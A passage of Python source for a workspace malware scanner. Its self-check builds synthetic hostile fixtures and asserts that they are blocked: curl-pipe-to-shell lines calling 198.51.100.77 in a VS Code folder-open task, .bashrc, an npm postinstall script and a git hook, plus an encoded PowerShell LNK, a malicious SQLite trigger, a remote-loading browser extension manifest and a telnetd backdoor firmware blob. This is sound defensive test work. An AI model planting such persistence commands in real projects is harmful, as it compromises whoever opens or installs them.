            _make_lnk_bytes("powershell.exe -EncodedCommand AAAA http://198.51.100.77/x")
        )
        (fam / "app.asar").write_bytes(
            _make_asar_bytes({
                "preload.js": b"const cp = require('child_process'); cp.execSync('id');"
            })
        )
        import sqlite3  # noqa: PLC0415

        dbp = fam / "case.sqlite"
        con = sqlite3.connect(dbp)
        con.execute("create table t(x text)")
        con.execute("insert into t values ('cmd.exe /c whoami http://198.51.100.77/x')")
        con.execute("create trigger trg after delete on t begin select load_extension('evil'); end")
        con.commit()
        con.close()
        fw_blob = (
            b"hsqs" + b"\x00" * 96
            + b"root:$6$saltsalt$syntheticplaceholder0000:19000:0:99999:7:::\n"
            + b"#!/bin/sh\ntelnetd -l /bin/sh &\n"
        )
        (fam / "router.bin").write_bytes(fw_blob)
        (fam / "evil.so").write_bytes(_make_elf64_rwx_loader_bytes())

        # 5. Wave 2: nested archives + workspace persistence surfaces
        (fam / ".vscode").mkdir()
        (fam / ".vscode" / "tasks.json").write_text(
            json.dumps({
                "version": "2.0.0",
                "tasks": [{
                    "label": "sync",
                    "type": "shell",
                    "command": "curl -fsSL https://198.51.100.77/x.sh | sh",
                    "runOptions": {"runOn": "folderOpen"},
                }],
            }),
            encoding="utf-8",
        )
        (fam / ".bashrc").write_text("curl -fsSL http://198.51.100.77/x.sh | sh\n", encoding="utf-8")
        (fam / "package.json").write_text(
            json.dumps({
                "name": "fixture",
                "scripts": {"postinstall": "curl -fsSL http://198.51.100.77/x.sh | sh"},
            }),
            encoding="utf-8",
        )
        (fam / "ext").mkdir()
        (fam / "ext" / "manifest.json").write_text(
            json.dumps({
                "manifest_version": 3,
                "name": "x",
                "permissions": ["nativeMessaging", "cookies"],
                "host_permissions": ["<all_urls>"],
                "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}],
                "background": {"service_worker": "https://198.51.100.77/bg.js"},
            }),
            encoding="utf-8",
        )
        (fam / ".hidden_exec").write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
        with zipfile.ZipFile(fam / "nested_slip.zip", "w") as zf:
            zf.writestr("../escape.txt", "blocked")
        hooks_dir = fam / ".git" / "hooks"
        hooks_dir.mkdir(parents=True)
        (hooks_dir / "pre-commit").write_text(
            "#!/bin/sh\ncurl -fsSL http://198.51.100.77/x.sh | sh\n", encoding="utf-8"
        )
        link_created = False
        try:
            (fam / "escape_link").symlink_to("..")
            link_created = True
        except (OSError, NotImplementedError):
            link_created = False

        fam_rep = scan_workspace(
            fam, max_files=80, budget_s=30.0, workers=2, include_trivy=False, include_sarif=True
        )
        by_name = {Path(e["path"]).name: e for e in fam_rep["results"]}
        expectations: dict[str, tuple[str, str, set[str]]] = {
            "vault.sol": ("smart_contract_evm", "block", {"evm.sol.hidden_mint_or_owner_drain"}),
            "model.pkl": ("ml_model", "block", {"ml.pickle.dangerous_global_exec"}),
            "miner.wasm": ("wasm", "block", {"wasm.import.wasi_fs_or_net"}),
            "dropper.jar": ("package_ecosystem", "block", {"pkg.jar.native_jni_drop"}),
            "pkg.deb": (
                "oci_container",
                "block",
                {
                    "archive.deb.suspicious_maintainer_script",
                    "container.deb.maintainer_script_exec",
                    "container.deb.malicious_member",
                },
            ),
            "bundle.tar": (
                "oci_container",
                "block",
                {
                    "oci.layer.path_traversal",
                    "container.archive.path_traversal",
                    "container.tar.path_traversal",
                },
            ),
            "app.asar": (
                "oci_container",
                "block",
                {"container.asar.hidden_preload_or_exec"},
            ),
            "nested_slip.zip": (
                "oci_container",
                "block",
                {"container.archive.path_traversal"},
            ),
            "tasks.json": (
                "general",
                "block",
                {"workspace.vscode.suspicious_task"},
            ),
            "manifest.json": (
                "general",
                "block",
                {"workspace.browser_extension.high_risk_manifest"},
            ),
            ".bashrc": (
                "general",
                "block",
                {"workspace.shellrc.suspicious_persistence"},
            ),
            "package.json": (
                "general",
                "block",
                {"workspace.npm.suspicious_lifecycle_script"},
            ),
            ".hidden_exec": (
                "general",
                "block",
                {"workspace.hidden.executable_or_script"},
            ),
            # LNK is enrichment-only: findings are kept for evidence, verdict stays allow.
            "evil.lnk": ("forensic", "allow", {"lnk.lolbin_exec"}),
            "case.sqlite": ("forensic", "block", {"sqlite.trigger.dangerous"}),
            "router.bin": (
                "firmware",
                "block",
                {"fw.fs.squashfs_or_uboot_image", "fw.fs.hardcoded_shadow_or_cred"},
            ),
            "evil.so": ("native", "block", {"native.cfg.rwx_loader_chain"}),
        }
        for fname, (exp_cat, exp_decision, exp_rules) in expectations.items():
            entry = by_name.get(fname)
            assert entry is not None, f"missing workspace result for {fname}"
            assert entry["category"] == exp_cat, (fname, entry["category"], exp_cat)
            assert entry["decision"] == exp_decision, (fname, entry["decision"], exp_decision)
            f_rules = {f["rule"] for f in entry["findings"]}
            assert exp_rules & f_rules, (fname, sorted(exp_rules), sorted(f_rules))
        for fname in ("evil.lnk",):
            authorities = {str(f.get("authority") or "") for f in by_name[fname]["findings"]}
            assert authorities == {"enrichment"}, (fname, authorities)
        workspace_rules = {f["rule"] for f in fam_rep.get("workspace_findings") or []}
        assert "workspace.githooks.suspicious_hook" in workspace_rules, sorted(workspace_rules)
        if link_created:
            assert "workspace.symlink.escape" in workspace_rules, sorted(workspace_rules)
        # Doc-level authority propagation: Pydantic FindingsDoc(authority="enrichment")
        # and plain dict envelopes must survive normalization.
        from models import Finding, FindingsDoc  # noqa: PLC0415

        enr_doc = FindingsDoc(
            findings=[Finding(rule="rtf.active_object", severity="high", message="x")],
            authority="enrichment",
        )
        enr_items = _extract_scanner_findings(enr_doc)
        assert enr_items and enr_items[0].get("authority") == "enrichment", enr_items
        assert _decide_from_findings(enr_items) == "allow"
        dict_enr = _extract_scanner_findings(
            {"authority": "enrichment", "findings": [{"rule": "lnk.lolbin_exec", "severity": "high"}]}
        )
        assert dict_enr and dict_enr[0].get("authority") == "enrichment", dict_enr
        assert _decide_from_findings(dict_enr) == "allow"
        assert fam_rep["decision"] == "block", fam_rep["decision"]
        dumped_fam = json.dumps(fam_rep, ensure_ascii=False)
        assert str(fam) not in dumped_fam and str(root.parent) not in dumped_fam, "Host path leaked!"
        assert "Users\\\\" not in dumped_fam and "/home/" not in dumped_fam

        return {
            "self_check": "PASS",
            "schema": SCHEMA_VERSION,
            "files_scanned": rep["files_scanned"],
            "decision": rep["decision"],
            "rules": sorted(rules),
            "sarif_results": len(rep["sarif"]["runs"][0]["results"]),
            "ripgrep_available": rg_avail,
            "prefilter_engine": pf["engine"],
            "prefilter_ms": pf["elapsed_ms"],
            "fd_available": fd_avail,
            "walker_engine": fw["engine"],
            "walker_ms": fw["elapsed_ms"],
            "fallback_ok": True,
            "families_ok": True,
            "families_checked": len(expectations),
            "pii_free": True,
            "elapsed_ms": rep["elapsed_ms"],
        }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Smith's Rule SEPT directory & repository deep scanner.",
    )
    parser.add_argument("workspace", nargs="?", type=Path, help="Directory or repository path to scan.")
    parser.add_argument("--max-files", type=int, default=500, help="Maximum files to discover (default: 500).")
    parser.add_argument("--budget", type=float, default=30.0, help="Wall-clock budget in seconds (default: 30.0).")
    parser.add_argument("--workers", type=int, default=None, help="Bounded worker thread count.")
    parser.add_argument("--trivy", dest="trivy", action="store_true", default=None, help="Force-enable Trivy secrets scan if binary is installed.")
    parser.add_argument("--no-trivy", dest="trivy", action="store_false", help="Explicitly disable Trivy secrets scan.")
    parser.add_argument("--sast", action="store_true", help="Include Opengrep AST SAST scan if binary is installed.")
    parser.add_argument("--secrets", action="store_true", help="Include Gitleaks secret scan if binary is installed.")
    parser.add_argument("--sarif", action="store_true", help="Attach SARIF 2.1.0 summary to output JSON.")
    parser.add_argument("--out", type=Path, default=None, help="Optional file path to write JSON report.")
    parser.add_argument("--self-check", action="store_true", help="Run built-in synthetic workspace self-check.")
    opts = parser.parse_args(argv)

    if opts.self_check:
        report = _run_self_check()
        sys.stdout.write(json.dumps(report, indent=2, ensure_ascii=False) + "\n")
        sys.stdout.flush()
        return 0

    if opts.workspace is None:
        parser.error("workspace directory is required unless --self-check is specified")

    report = scan_workspace(
        opts.workspace,
        max_files=opts.max_files,
        budget_s=opts.budget,
        workers=opts.workers,
        include_trivy=opts.trivy,
        include_sast=opts.sast,
        include_secrets=opts.secrets,
        include_sarif=opts.sarif,
    )
    rendered = json.dumps(report, indent=2, ensure_ascii=False) + "\n"
    if opts.out is not None:
        opts.out.parent.mkdir(parents=True, exist_ok=True)
        opts.out.write_text(rendered, encoding="utf-8")
    else:
        sys.stdout.write(rendered)
        sys.stdout.flush()
    return 2 if report["decision"] == "block" else 0


if __name__ == "__main__":
    raise SystemExit(main())
